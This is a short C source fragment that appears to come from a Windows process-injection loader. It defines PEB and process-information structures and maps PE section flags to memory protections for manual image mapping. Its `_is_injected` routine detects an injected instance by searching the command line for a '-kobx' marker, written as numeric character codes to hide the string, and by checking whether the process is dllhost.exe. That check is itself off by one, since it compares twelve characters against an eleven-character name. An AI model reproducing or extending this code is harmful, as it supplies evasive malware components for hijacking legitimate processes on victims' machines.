#include "sysc.h"
typedef struct { PVOID r1; PVOID peb; PVOID r2[2]; ULONG_PTR pid; PVOID r3; } PBI;
typedef struct { USHORT Length; USHORT MaximumLength; PWSTR Buffer; } US;
static DWORD _prot(DWORD c){ if(c & IMAGE_SCN_MEM_EXECUTE) return (c & IMAGE_SCN_MEM_WRITE) ? PAGE_EXECUTE_READWRITE : PAGE_EXECUTE_READ; if(c & IMAGE_SCN_MEM_WRITE) return PAGE_READWRITE; return PAGE_READONLY; }
int _is_injected(void) { const WCHAR* c = GetCommandLineW(); while (*c) { if (c[0]==45&&c[1]==107&&c[2]==111&&c[3]==98&&c[4]==120) return 1; c++; } WCHAR m[MAX_PATH]; DWORD n = GetModuleFileNameW(0, m, MAX_PATH); if (n > 12 && !lstrcmpiW(m + n - 12, L"dllhost.exe")) return 1; return 0; }
